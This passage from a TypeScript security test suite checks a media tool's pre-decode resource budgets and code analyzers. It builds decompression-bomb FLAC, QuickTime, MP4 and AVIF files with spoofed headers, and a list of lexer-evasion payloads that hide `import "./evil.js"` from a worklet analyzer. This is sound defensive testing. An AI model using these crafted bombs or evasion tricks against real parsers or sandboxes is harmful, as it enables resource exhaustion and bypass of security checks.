      constructor() { super("img"); this._src = ""; this._currentSrc = ""; this._srcset = ""; this._complete = false; }
      get src() { return this._src; }
      set src(v) { this._src = String(v); }
      get currentSrc() { return this._currentSrc; }
      get srcset() { return this._srcset; }
      set srcset(v) { this._srcset = String(v); }
      get complete() { return this._complete; }
      get naturalWidth() { return 0; }
      get naturalHeight() { return 0; }
      async decode() { nativeDecodeCalls++; }
    }
    globalThis.Node = FakeNode;
    globalThis.Element = FakeElement;
    globalThis.HTMLSourceElement = FakeSource;
    globalThis.HTMLImageElement = FakeImage;
    installGraphicsAllocationGuards();
    const gl = new FakeWebGL2();
    assert.equal(gl.getExtension("WEBGL_shader_pixel_local_storage"), null, "WEBGL_shader_pixel_local_storage must be blocked");
    assert.equal(gl.getExtension("webgl_shader_pixel_local_storage"), null, "lowercase webgl_shader_pixel_local_storage must be blocked");
    assert.notEqual(gl.getExtension("EXT_color_buffer_float"), null, "other benign WebGL2 extensions stay allowed");
    const pic = new FakeElement("picture");
    const srcEl = new FakeSource();
    srcEl.srcset = "https://example.test/bomb-6000x6000.png";
    const img = new FakeImage();
    srcEl._parentElement = pic;
    img._parentElement = pic;
    pic._firstChild = srcEl;
    srcEl._nextSibling = img;
    await assert.rejects(() => img.decode(), /maximum rasterization area|exceeds/i);
    assert.equal(nativeDecodeCalls, 0, "native img.decode() must never run when <picture><source srcset> fails pre-decode header check");
    console.log("GRAPHICS_PASS36_OK");
  `;
  const gRun = spawnSync(process.execPath, ["--input-type=module", "-e", graphicsScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(gRun.status, 0, `Pass 36 graphics child test failed:\n${gRun.stderr}`);
  assert.match(gRun.stdout, /GRAPHICS_PASS36_OK/);

  // 5. 32-bit FLAC (ssCode === 7, RFC 9639) with STREAMINFO totalSamples=0 must be scanned and bounded.
  const flacCrc8 = (data: Uint8Array, start: number, end: number): number => {
    let crc = 0;
    for (let i = start; i < end; i++) {
      crc ^= data[i];
      for (let bit = 0; bit < 8; bit++) {
        crc = (crc & 0x80) !== 0 ? ((crc << 1) ^ 0x07) & 0xff : (crc << 1) & 0xff;
      }
    }
    return crc;
  };
  const makeFlac32BitStream = (frameCount: number): Uint8Array => {
    // 4-byte "fLaC" + 4-byte LAST STREAMINFO header (len=34) + 34-byte STREAMINFO (totalSamples=0, 8ch, 8000 Hz)
    // + frameCount valid 32-bit FLAC frame headers (bsCode=5 -> 4608 samples, srCode=4 -> 8000 Hz, chCode=7 -> 8 ch, ssCode=7 -> 32-bit).
    const frameSize = 8;
    const out = new Uint8Array(42 + frameCount * frameSize);
    out.set([0x66, 0x4c, 0x61, 0x43, 0x80, 0x00, 0x00, 0x22], 0);
    // STREAMINFO bytes 10..17: 20-bit sr=8000 (0x01f40), 3-bit ch-1=7, 5-bit bps-1=31, 36-bit totalSamples=0
    out[18] = 0x01;
    out[19] = 0xf4;
    out[20] = 0x0f;
    out[21] = 0xf0;
    for (let f = 0; f < frameCount; f++) {
      const off = 42 + f * frameSize;
      out[off] = 0xff;
      out[off + 1] = 0xf8;
      out[off + 2] = 0x54; // bsCode=5 (4608), srCode=4 (8000 Hz)
      out[off + 3] = 0x7e; // chCode=7 (8 ch), ssCode=7 (32-bit), reserved=0
      out[off + 4] = f & 0x7f; // 1-byte UTF-8 frame number
      out[off + 5] = flacCrc8(out, off, off + 5);
    }
    return out;
  };
  const flac32Est = estimateEncodedAudioSamples(makeFlac32BitStream(200), 10_000_000, 48_000);
  // Each 8 kHz 8-ch 4608-sample frame resamples to 48 kHz as 4608 * 8 * 6 = 221,184 samples -> 200 frames = 44.2M > 10M.
  assert.equal(flac32Est.ok, false, "32-bit FLAC (ssCode=7) frames with STREAMINFO totalSamples=0 must be accounted and rejected past budget");

  // 6. QuickTime stsd v2 reads float64 audioSampleRate at +40 and uint32 numAudioChannels at +48 (not +36/+44).
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const res = new Uint8Array(8 + body.length);
    new DataView(res.buffer).setUint32(0, res.length, false);
    for (let i = 0; i < 4; i++) res[4 + i] = type.charCodeAt(i);
    res.set(body, 8);
    return res;
  };
  const concat = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((s, p) => s + p.length, 0);
    const out = new Uint8Array(total);
    let o = 0;
    for (const p of parts) {
      out.set(p, o);
      o += p.length;
    }
    return out;
  };
  const stsdV2Entry = new Uint8Array(72);
  const stsdV2View = new DataView(stsdV2Entry.buffer);
  stsdV2View.setUint32(0, 72, false);
  stsdV2Entry.set([0x6c, 0x70, 0x63, 0x6d], 4); // "lpcm"
  stsdV2View.setUint16(16, 2, false); // qtVer = 2
  stsdV2View.setUint32(36, 0x40e77000, false); // spoofed sizeOfStructOnly = high 32 bits of 48000.0
  stsdV2View.setFloat64(40, 3000, false); // real audioSampleRate = 3000 Hz (16x resample to 48 kHz)
  stsdV2View.setUint32(48, 32, false); // real numAudioChannels = 32
  stsdV2View.setUint32(52, 0x7f000000, false);
  stsdV2View.setUint32(56, 8, false); // constBitsPerChannel = 8
  stsdV2View.setUint32(60, 0x0c, false);
  stsdV2View.setUint32(64, 32, false); // constBytesPerAudioPacket = 32
  stsdV2View.setUint32(68, 1, false); // constLPCMFramesPerAudioPacket = 1
  const stsdBody = concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), stsdV2Entry);
  const stszBody = new Uint8Array(12);
  new DataView(stszBody.buffer).setUint32(4, 1, false); // fixedSize = 1
  new DataView(stszBody.buffer).setUint32(8, 62500, false); // count = 62500 frames -> 62500 * 32 ch * 16 = 32,000,000 samples
  const hdlrBody = new Uint8Array(16);
  hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8); // "soun"
  const qtMp4 = concat(
    box("ftyp", new Uint8Array([0x71, 0x74, 0x20, 0x20, 0, 0, 0, 0])),
    box("moov", box("trak", concat(box("mdia", concat(box("hdlr", hdlrBody), box("minf", box("stbl", concat(box("stsd", stsdBody), box("stsz", stszBody))))))))),
  );
  const qtEst = estimateEncodedAudioSamples(qtMp4, 31_999_999, 48_000);
  assert.equal(qtEst.ok, false, "QuickTime stsd v2 with spoofed sizeOfStructOnly + 3000 Hz / 32 ch lpcm must be estimated at 32M samples and rejected");

  // 7. Superdough createFeedbackDelay / createVowelFilter replacement prevents VowelNode/FeedbackDelayNode prototype & NativeDelayNode leaks.
  const superdoughIsoScript = `
    import assert from "node:assert/strict";
    import { installAudioAllocationGuards, lockWebAudioPrototypes } from "./shared/audio-budget.ts";
    class FakeAudioParam {
      constructor() { this._v = 0; }
      get value() { return this._v; }
      set value(v) { this._v = v; }
      setValueAtTime(v) { this._v = v; return this; }
    }
    class FakeAudioNode {
      constructor(ctx) { this._ctx = ctx; }
      get context() { return this._ctx; }
      connect(dst) { return dst; }
      disconnect() {}
    }
    class FakeGainNode extends FakeAudioNode {
      constructor(ctx) { super(ctx); this.gain = new FakeAudioParam(); }
    }
    class FakeBiquadFilterNode extends FakeAudioNode {
      constructor(ctx) { super(ctx); this._type = "lowpass"; this.Q = new FakeAudioParam(); this.frequency = new FakeAudioParam(); }
      get type() { return this._type; }
      set type(v) { this._type = v; }
    }
    class FakeDelayNode extends FakeAudioNode {
      constructor(ctx, opts) { super(ctx); this.delayTime = new FakeAudioParam(); this._opts = opts; this.channelCount = 2; this.channelCountMode = "max"; }
    }
    class FakeBaseAudioContext {
      constructor(sr = 48000) { this.sampleRate = sr; }
      createDelay(mdt) { return new FakeDelayNode(this, { maxDelayTime: mdt }); }
      createGain() { return new FakeGainNode(this); }
      createBiquadFilter() { return new FakeBiquadFilterNode(this); }
    }
    globalThis.AudioParam = FakeAudioParam;
    globalThis.AudioNode = FakeAudioNode;
    globalThis.GainNode = FakeGainNode;
    globalThis.BiquadFilterNode = FakeBiquadFilterNode;
    globalThis.DelayNode = FakeDelayNode;
    globalThis.BaseAudioContext = FakeBaseAudioContext;
    // Simulate Superdough's pre-guard module-load prototype extensions.
    class LegacyFeedbackDelayNode extends FakeDelayNode {}
    class LegacyVowelNode extends FakeGainNode {}
    FakeBaseAudioContext.prototype.createFeedbackDelay = function (w, t, fb) { return new LegacyFeedbackDelayNode(this); };
    FakeBaseAudioContext.prototype.createVowelFilter = function (letter) { return new LegacyVowelNode(this); };

    const budget = installAudioAllocationGuards({ maxSamples: 1_000_000 });
    lockWebAudioPrototypes();
    const ctx = new FakeBaseAudioContext(48000);
    // Non-finite arguments must throw BEFORE reserving DelayNode budget.
    assert.throws(() => ctx.createFeedbackDelay(Number.NaN, 0.25, 0.4), TypeError);
    assert.equal(budget.liveSamples(), 0, "failed createFeedbackDelay must not leak delay budget");
    // Omitted / partial arguments must use finite defaults cleanly.
    const fdDefault = ctx.createFeedbackDelay();
    assert.equal(fdDefault.delayTime.value, 0.25);
    const fd = ctx.createFeedbackDelay(0.5, 0.25, 0.4);
    assert.equal(Object.getPrototypeOf(fd), FakeDelayNode.prototype, "createFeedbackDelay must return plain DelayNode with sealed prototype");
    assert.equal(Object.getPrototypeOf(fd).constructor, globalThis.DelayNode, "DelayNode prototype constructor must be CappedDelayNode, never raw NativeDelayNode");
    assert.ok(budget.liveSamples() > 0, "createFeedbackDelay must bill DelayNode budget");
    assert.throws(() => { Object.getPrototypeOf(fd).connect = () => {}; }, TypeError, "DelayNode.prototype.connect must reject tampering");
    const vf = ctx.createVowelFilter("a");
    assert.equal(Object.getPrototypeOf(vf), FakeGainNode.prototype, "createVowelFilter must return plain GainNode with sealed prototype");
    assert.throws(() => { Object.getPrototypeOf(vf).connect = () => {}; }, TypeError, "GainNode.prototype.connect must reject tampering");
    assert.throws(() => ctx.createVowelFilter("toString"), /unknown vowel/, "createVowelFilter must reject Object.prototype keys");
    vf.disconnect();
    assert.equal(vf.makeupGain, null);
    console.log("SUPERDOUGH_AUDIO_PASS36_OK");
  `;
  const sdRun = spawnSync(process.execPath, ["--input-type=module", "-e", superdoughIsoScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(sdRun.status, 0, `Pass 36 Superdough audio child test failed:\n${sdRun.stderr}`);
  assert.match(sdRun.stdout, /SUPERDOUGH_AUDIO_PASS36_OK/);

  // 8. electron/ditto.ts binds stored endpoint keys to their router and API origins via shared assertMatchingDittoOrigins.
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  const httpSrc = readFileSync(resolve(process.cwd(), "shared", "http.ts"), "utf8");
  assert.match(dittoSrc, /SECRET_ENDPOINT_API_ORIGIN/);
  assert.match(dittoSrc, /SECRET_ENDPOINT_ROUTER_ORIGIN/);
  assert.match(dittoSrc, /boundRouterBase === activeRouterBase/);
  assert.match(dittoSrc, /assertMatchingDittoOrigins\(issuingApiBase, targetRouterBase\)/);
  assert.match(httpSrc, /Refusing to mint an endpoint key on a non-default DITTO_API_BASE without a matching DITTO_ROUTER_BASE/);
  assert.match(dittoSrc, /storedApiBase !== activeApiBase/);

  // 9. cli/browser.ts initScript() blocks @import blob: in <style> and checks active ServiceWorker controller,
  //    and cli/render-page/main.ts enables lockScopeGlobals: true.
  const browserSrc = readFileSync(resolve(process.cwd(), "cli", "browser.ts"), "utf8");
  assert.match(browserSrc, /@import with blob: URLs inside <style> is disabled/);
  assert.match(browserSrc, /Active ServiceWorker controller detected/);
  const renderPageSrc = readFileSync(resolve(process.cwd(), "cli", "render-page", "main.ts"), "utf8");
  assert.match(renderPageSrc, /lockScopeGlobals:\s*true/);
});

test("Pass 37: Worklet for-of LHS/escaped-await-using lexer, ID3v2 0xFF & MP4 esds AOT parsers, AVIF grid/stsd bounds, and CLI Float32 biquad/gain clamping", async () => {
  // 1. Worklet analyzer detects static imports hidden after escaped `for (await using ... of /.../)`
  //    and `for (class/function/function*/extends ... of /.../)` left-hand-side expressions.
  const workletPayloads = [
    `async function f() { for (await u\\u0073ing x of /[/*]/) {} }\nimport "./evil.js";\n// */ 1]){} }`,
    `async function f() { for (await \\u{75}sing x of /[/*]/) {} }\nimport "./evil.js";\n// */ 1]){} }`,
    `async function f() { for (await u\\u0073ing of of /[/*]/) {} }\nimport "./evil.js";\n// */ 1]){} }`,
    `for (class of {}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (class of extends A {}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (class C extends A {}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (class extends of {}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (function of(){}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (function* (){}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (function* of(){}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
    `for (async function* of(){}.x of /[/*]/) {}\nimport "./evil.js";\n// */ 1]){}`,
  ];
  for (const src of workletPayloads) {
    const specs = extractWorkletModuleSpecifiers(src);
    assert.deepEqual(specs, ["./evil.js"], `worklet analyzer must extract static import for: ${src.split("\n")[0]}`);
  }
  assert.throws(
    () => extractWorkletModuleSpecifiers("const u\\u00 = 1;"),
    /Invalid unicode escape/,
    "malformed identifier unicode escape must fail closed",
  );

  // 2. ID3v2 version bytes 0xFF must fail closed so Chromium's FFmpeg cannot reject the ID3v2 tag
  //    and probe hidden raw MP3/ADTS frames while the pre-decode estimator skips to a trailing WAV.
  const makeTinyWav = () => {
    const wav = new Uint8Array(46);
    wav.set(new TextEncoder().encode("RIFF"), 0);
    new DataView(wav.buffer).setUint32(4, 38, true);
    wav.set(new TextEncoder().encode("WAVEfmt "), 8);
    new DataView(wav.buffer).setUint32(16, 16, true);
    new DataView(wav.buffer).setUint16(20, 1, true); // PCM
    new DataView(wav.buffer).setUint16(22, 1, true); // mono
    new DataView(wav.buffer).setUint32(24, 48_000, true);
    new DataView(wav.buffer).setUint32(28, 96_000, true);
    new DataView(wav.buffer).setUint16(32, 2, true);
    new DataView(wav.buffer).setUint16(34, 16, true);
    wav.set(new TextEncoder().encode("data"), 36);
    new DataView(wav.buffer).setUint32(40, 2, true);
    return wav;
  };
  const makeFakeId3WithWav = (verMajor: number, verMinor: number) => {
    const wav = makeTinyWav();
    const bodyLen = 16;
    const out = new Uint8Array(10 + bodyLen + wav.length);
    out.set([0x49, 0x44, 0x33, verMajor, verMinor, 0x00, 0x00, 0x00, 0x00, bodyLen], 0);
    out.set(wav, 10 + bodyLen);
    return out;
  };
  assert.equal(estimateEncodedAudioSamples(makeFakeId3WithWav(0x03, 0x00), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, true);
  assert.equal(estimateEncodedAudioSamples(makeFakeId3WithWav(0xff, 0x00), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false);
  assert.equal(estimateEncodedAudioSamples(makeFakeId3WithWav(0x03, 0xff), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false);

  // 3. MP4 esds AudioObjectType validation: AOT 32/33/34 (MP1/MP2/MP3 under OTI 0x40) must enforce
  //    stream-parsed MP3 byte-rate bounds; AOT 36 (ALS) and truncated ASC must fail closed; AAC-LC passes.
  const u32be = (n: number) => new Uint8Array([(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255]);
  const enc = (s: string) => new TextEncoder().encode(s);
  const cat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((s, p) => s + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => cat(u32be(8 + body.length), enc(type), body);
  const makeMp4WithAsc = (ascBytes: Uint8Array, stszSampleBytes: number) => {
    const entryHdr = new Uint8Array(28);
    entryHdr[7] = 1;
    entryHdr[17] = 1; // 1 ch
    entryHdr[24] = 0xbb;
    entryHdr[25] = 0x80; // 48000 Hz
    const decSpec = cat(new Uint8Array([0x05, ascBytes.length]), ascBytes);
    const decCfg = cat(new Uint8Array([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec);
    const esDescr = cat(new Uint8Array([0x03, 3 + decCfg.length, 0, 1, 0]), decCfg);
    const esds = box("esds", cat(new Uint8Array(4), esDescr));
    const stsd = box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("mp4a", cat(entryHdr, esds))));
    const stts = box("stts", cat(u32be(0), u32be(1), u32be(1), u32be(1024)));
    const stsz = box("stsz", cat(u32be(0), u32be(stszSampleBytes), u32be(1)));
    const mdhd = box("mdhd", cat(u32be(0), u32be(0), u32be(0), u32be(48_000), u32be(1024), u32be(0)));
    const hdlr = box("hdlr", cat(u32be(0), u32be(0), enc("soun"), new Uint8Array(12)));
    return cat(
      box("ftyp", enc("isom\0\0\0\0isom")),
      box("moov", box("trak", box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(stsd, stts, stsz))))))),
    );
  };
  // AOT 2 (AAC-LC), srIdx 3 (48kHz), chCfg 1 -> 00010 0011 0001 000 = 0x11 0x88
  const validAacMp4 = makeMp4WithAsc(new Uint8Array([0x11, 0x88]), 512);
  assert.equal(estimateEncodedAudioSamples(validAacMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, true);
  // AOT 34 (MP3: 5-bit 31 + 6-bit 2), srIdx 3, chCfg 1 -> 11111 000010 0011 0001 00000 -> 0xF8 0x46 0x20
  const mp3Aot34Bomb = makeMp4WithAsc(new Uint8Array([0xf8, 0x46, 0x20]), 400_000);
  assert.equal(estimateEncodedAudioSamples(mp3Aot34Bomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false);
  // AOT 36 (ALS: 5-bit 31 + 6-bit 4), srIdx 3, chCfg 1 -> 11111 000100 0011 0001 00000 -> 0xF8 0x86 0x20
  const alsAot36 = makeMp4WithAsc(new Uint8Array([0xf8, 0x86, 0x20]), 512);
  assert.equal(estimateEncodedAudioSamples(alsAot36, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false);
  // Truncated 1-byte ASC must fail closed.
  const truncAsc = makeMp4WithAsc(new Uint8Array([0x11]), 512);
  assert.equal(estimateEncodedAudioSamples(truncAsc, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false);

  // 4. AVIF derived `grid`/`iovl` item dimensions are inspected from `iloc` even if `ispe` is forged small,
  //    and malformed/oversized `stsd` boxes fail closed.
  const makeAvifDerived = (kind: "grid" | "iovl", outW: number, outH: number) => {
    // Minimal OBU_SEQUENCE_HEADER (reduced_still_picture_header=1, 64x64)
    const av1Tile = new Uint8Array([0x0a, 0x04, 0x18, 0x15, 0x7f, 0xf8]);
    const derivedPayload =
      kind === "grid"
        ? new Uint8Array([
            0x00, 0x01, // version=0, flags=1 (32-bit output dims)
            0x00, 0x00, // 1x1 grid
            (outW >>> 24) & 255, (outW >>> 16) & 255, (outW >>> 8) & 255, outW & 255,
            (outH >>> 24) & 255, (outH >>> 16) & 255, (outH >>> 8) & 255, outH & 255,
          ])
        : new Uint8Array([
            0x00, 0x01, // version=0, flags=1 (32-bit output dims)
            0, 0, 0, 0, 0, 0, 0, 0, // canvas_fill_value (4x u16)
            (outW >>> 24) & 255, (outW >>> 16) & 255, (outW >>> 8) & 255, outW & 255,
            (outH >>> 24) & 255, (outH >>> 16) & 255, (outH >>> 8) & 255, outH & 255,
          ]);
    const infe1 = box("infe", cat(new Uint8Array([2, 0, 0, 0, 0, 1, 0, 0]), enc("av01"), new Uint8Array([0])));
    const infe2 = box("infe", cat(new Uint8Array([2, 0, 0, 0, 0, 2, 0, 0]), enc(kind), new Uint8Array([0])));
    const iinf = box("iinf", cat(new Uint8Array([0, 0, 0, 0, 0, 2]), infe1, infe2));
    const idat = box("idat", cat(av1Tile, derivedPayload));
    const iloc = box("iloc", cat(
      new Uint8Array([1, 0, 0, 0, 0x44, 0x00, 0x00, 0x02]),
      new Uint8Array([0, 1, 0, 1, 0, 0, 0, 1]), u32be(0), u32be(av1Tile.length),
      new Uint8Array([0, 2, 0, 1, 0, 0, 0, 1]), u32be(av1Tile.length), u32be(derivedPayload.length),
    ));
    const ispe = box("ispe", cat(new Uint8Array(4), u32be(64), u32be(64)));
    const iprp = box("iprp", box("ipco", ispe));
    const meta = box("meta", cat(new Uint8Array(4), iinf, iprp, iloc, idat));
    return cat(box("ftyp", enc("avif\0\0\0\0avifmif1")), meta);
  };
  const gridInsp = inspectEncodedImageDimensions(makeAvifDerived("grid", 16_384, 16_384));
  assert.equal(gridInsp.ok, true);
  if (gridInsp.ok) {
    assert.ok(gridInsp.width >= 16_384 && gridInsp.height >= 16_384, `AVIF grid payload dimensions must not be hidden by small ispe: ${JSON.stringify(gridInsp)}`);
  }
  const iovlInsp = inspectEncodedImageDimensions(makeAvifDerived("iovl", 12_000, 10_000));
  assert.equal(iovlInsp.ok, true);
  if (iovlInsp.ok) {
    assert.ok(iovlInsp.width >= 12_000 && iovlInsp.height >= 10_000, `AVIF iovl payload dimensions must not be hidden by small ispe: ${JSON.stringify(iovlInsp)}`);
  }
  const badStsdAvif = cat(
    box("ftyp", enc("avis\0\0\0\0avismsf1")),
    box("moov", box("trak", box("mdia", box("minf", box("stbl", box("stsd", cat(u32be(0), u32be(99)))))))),
  );
  assert.equal(inspectEncodedImageDimensions(badStsdAvif).ok, false, "AVIF stsd with >16 entries must fail closed");

  // 5. CLI Float32 biquad cascades and gain stages clamp extreme finite float32 samples (3.4e38)
  //    without poisoning master(), loudnessStats(), applyFilters(), simulatePhone(), or bandSurvival() with NaN/Infinity.
  const { applyFilters, butterworth, loudnessStats } = await import("../spectrum.ts");
  const { master, softClip } = await import("../master.ts");
  const { bandSurvival, phoneProfile, simulatePhone } = await import("../phone.ts");
  const sr = 48_000;
  const nFrames = sr * 4;
  const mkSpiked = () => {
    const ch0 = new Float32Array(nFrames);
    const ch1 = new Float32Array(nFrames);
    for (let i = 0; i < nFrames; i++) {
      const s = 0.2 * Math.sin((2 * Math.PI * 440 * i) / sr);
      ch0[i] = s;
      ch1[i] = s;
    }
    ch0[100] = 3.4e38;
    ch0[101] = -3.4e38;
    ch1[100] = 3.4e38;
    ch1[101] = -3.4e38;
    return [ch0, ch1];
  };
  const filtBuf = Float32Array.from(mkSpiked()[0]);
  applyFilters(filtBuf, butterworth("highpass", 120, sr, 4));
  for (let i = 0; i < filtBuf.length; i++) {
    assert.ok(Number.isFinite(filtBuf[i]), `applyFilters sample ${i} must remain finite`);
  }
  const lStats = loudnessStats(mkSpiked(), sr);
  assert.ok(Number.isFinite(lStats.integratedLufs), `loudnessStats integratedLufs must be finite, got ${lStats.integratedLufs}`);
  assert.ok(lStats.shortTermMaxLufs !== null && Number.isFinite(lStats.shortTermMaxLufs), `shortTermMaxLufs must be finite, got ${lStats.shortTermMaxLufs}`);
  assert.ok(lStats.momentaryMaxLufs !== null && Number.isFinite(lStats.momentaryMaxLufs), `momentaryMaxLufs must be finite, got ${lStats.momentaryMaxLufs}`);

  const mChannels = mkSpiked();
  const mRep = master(mChannels, sr);
  assert.ok(Number.isFinite(mRep.outputLufs), `master outputLufs must be finite, got ${mRep.outputLufs}`);
  assert.ok(Number.isFinite(mRep.outputTruePeakDb), `master outputTruePeakDb must be finite, got ${mRep.outputTruePeakDb}`);
  assert.ok(Number.isFinite(mRep.clipperDb), `master clipperDb must be finite, got ${mRep.clipperDb}`);
  for (const ch of mChannels) {
    for (let i = 0; i < ch.length; i++) {
      assert.ok(Number.isFinite(ch[i]), `master output sample ${i} must remain finite`);
    }
  }
  const scGains = [new Float32Array([1, 1, 1, 1])];
  assert.ok(Number.isFinite(softClip([new Float32Array([Infinity, -Infinity, NaN, 2.0])], -3, -1, scGains)));
  assert.equal(scGains[0][0], 0, "softClip must zero stem gain for +Infinity sample");
  assert.equal(scGains[0][1], 0, "softClip must zero stem gain for -Infinity sample");
  assert.equal(scGains[0][2], 0, "softClip must zero stem gain for NaN sample");
  assert.ok(scGains[0][3] > 0 && scGains[0][3] < 1, "softClip must preserve attenuated stem gain for clipped finite sample");

  const pSim = simulatePhone(mkSpiked(), sr, "iphone");
  assert.ok(Number.isFinite(pSim.compressorDb), `simulatePhone compressorDb must be finite, got ${pSim.compressorDb}`);
  assert.ok(Number.isFinite(pSim.limiterDb), `simulatePhone limiterDb must be finite, got ${pSim.limiterDb}`);
  for (const ch of pSim.channels) {
    for (let i = 0; i < ch.length; i++) {
      assert.ok(Number.isFinite(ch[i]), `simulatePhone sample ${i} must remain finite`);
    }
  }
  const surv = bandSurvival(mkSpiked(), sr, phoneProfile("iphone"));
  assert.ok(Number.isFinite(surv.totalKept), `bandSurvival totalKept must be finite, got ${surv.totalKept}`);
});

test("Pass 38: pre-decode ID3v2.3/MP4-elst/Ogg-Opus parsers, Transferable Streams, AVIF moov/meta shadowing, WebGL2 MSAA/compressedTex, CLI style CSS, and Float32 DSP bounds", async () => {
  const { estimateEncodedAudioSamples, MAX_UNTRUSTED_AUDIO_SAMPLES } = await import("../../shared/audio-budget.ts");
  const { inspectEncodedImageDimensions } = await import("../../shared/graphics-budget.ts");

  const enc = (s: string) => new TextEncoder().encode(s);
  const u32be = (n: number) => new Uint8Array([(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255]);
  const cat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((a, p) => a + p.length, 0));
    let o = 0;
    for (const p of parts) {
      out.set(p, o);
      o += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => cat(u32be(8 + body.length), enc(type), body);

  // 1. ID3v2.3 with footer flag (0x10) must fail closed (probe vs demux differential).
  const id3v23Footer = cat(
    new Uint8Array([0x49, 0x44, 0x33, 3, 0, 0x10, 0, 0, 0, 0]), // ID3v2.3 + invalid footer flag
    new Uint8Array([0x49, 0x44, 0x33, 4, 0, 0x00, 0, 0, 0, 0]),
    enc("fLaC"),
    new Uint8Array(38),
  );
  assert.equal(estimateEncodedAudioSamples(id3v23Footer, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "ID3v2.3 footer flag must fail closed");
  const id3v25Invalid = cat(new Uint8Array([0x49, 0x44, 0x33, 5, 0, 0x00, 0, 0, 0, 0]), new Uint8Array(32));
  assert.equal(estimateEncodedAudioSamples(id3v25Invalid, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "unsupported ID3v2 major version must fail closed");
  const id3v24Reserved = cat(new Uint8Array([0x49, 0x44, 0x33, 4, 0, 0x01, 0, 0, 0, 0]), new Uint8Array(32));
  assert.equal(estimateEncodedAudioSamples(id3v24Reserved, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "reserved ID3v2.4 flag bit must fail closed");

  // 2. MP4 `elst` short-segment packet replay (FLAC & PCM) must bill per non-empty edit entry.
  const makeMp4Elst = (fourcc: "fLaC" | "raw ", editCount: number) => {
    const mvhd = box("mvhd", cat(new Uint8Array(12), u32be(8000), u32be(8000), new Uint8Array(80)));
    const entryHdr = new Uint8Array(28);
    entryHdr[7] = 1;
    entryHdr[17] = fourcc === "fLaC" ? 8 : 2;
    entryHdr[24] = 0x1f;
    entryHdr[25] = 0x40; // 8000 Hz
    const stsd = box("stsd", cat(u32be(0), u32be(1), box(fourcc, entryHdr)));
    const stts = box("stts", cat(u32be(0), u32be(1), u32be(1), u32be(1)));
    const stsz = box("stsz", cat(u32be(0), u32be(34), u32be(1)));
    const mdhd = box("mdhd", cat(new Uint8Array(12), u32be(8000), u32be(1), u32be(0)));
    const hdlr = box("hdlr", cat(u32be(0), u32be(0), enc("soun"), new Uint8Array(12)));
    const elstEntries = new Uint8Array(editCount * 12);
    for (let i = 0; i < editCount; i++) {
      const off = i * 12;
      elstEntries[off + 3] = 1; // segment_duration = 1 tick
      // media_time = 0 (non-empty)
      elstEntries[off + 9] = 1; // media_rate_integer = 1
    }
    const elst = box("elst", cat(u32be(0), u32be(editCount), elstEntries));
    const edts = box("edts", elst);
    const trak = box("trak", cat(edts, box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(stsd, stts, stsz)))))));
    return cat(box("ftyp", enc("isom\0\0\0\0isom")), box("moov", cat(mvhd, trak)));
  };
  const flacElstBomb = makeMp4Elst("fLaC", 50);
  assert.equal(estimateEncodedAudioSamples(flacElstBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "MP4 FLAC 50-entry short-segment elst replay must exceed budget");
  const pcmElstBomb = makeMp4Elst("raw ", 3000);
  assert.equal(estimateEncodedAudioSamples(pcmElstBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "MP4 PCM 3000-entry short-segment elst replay must exceed budget");
  const singleEditOk = makeMp4Elst("raw ", 1);
  assert.equal(estimateEncodedAudioSamples(singleEditOk, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, true, "normal single-entry elst MP4 remains allowed");

  // 3. Ogg Opus empty continuation page (segCount === 0) must not reset continuation billing.
  const makeOggPage = (headerType: number, granLo: number, seq: number, segs: number[], payload: Uint8Array) => {
    const hdr = new Uint8Array(27 + segs.length);
    hdr.set(enc("OggS"), 0);
    hdr[5] = headerType;
    hdr[6] = granLo & 255;
    hdr[7] = (granLo >>> 8) & 255;
    hdr[8] = (granLo >>> 16) & 255;
    hdr[9] = (granLo >>> 24) & 255;
    hdr[14] = 1; // serial = 1
    hdr[18] = seq & 255;
    hdr[19] = (seq >>> 8) & 255;
    hdr[26] = segs.length;
    for (let i = 0; i < segs.length; i++) hdr[27 + i] = segs[i];
    return cat(hdr, payload);
  };
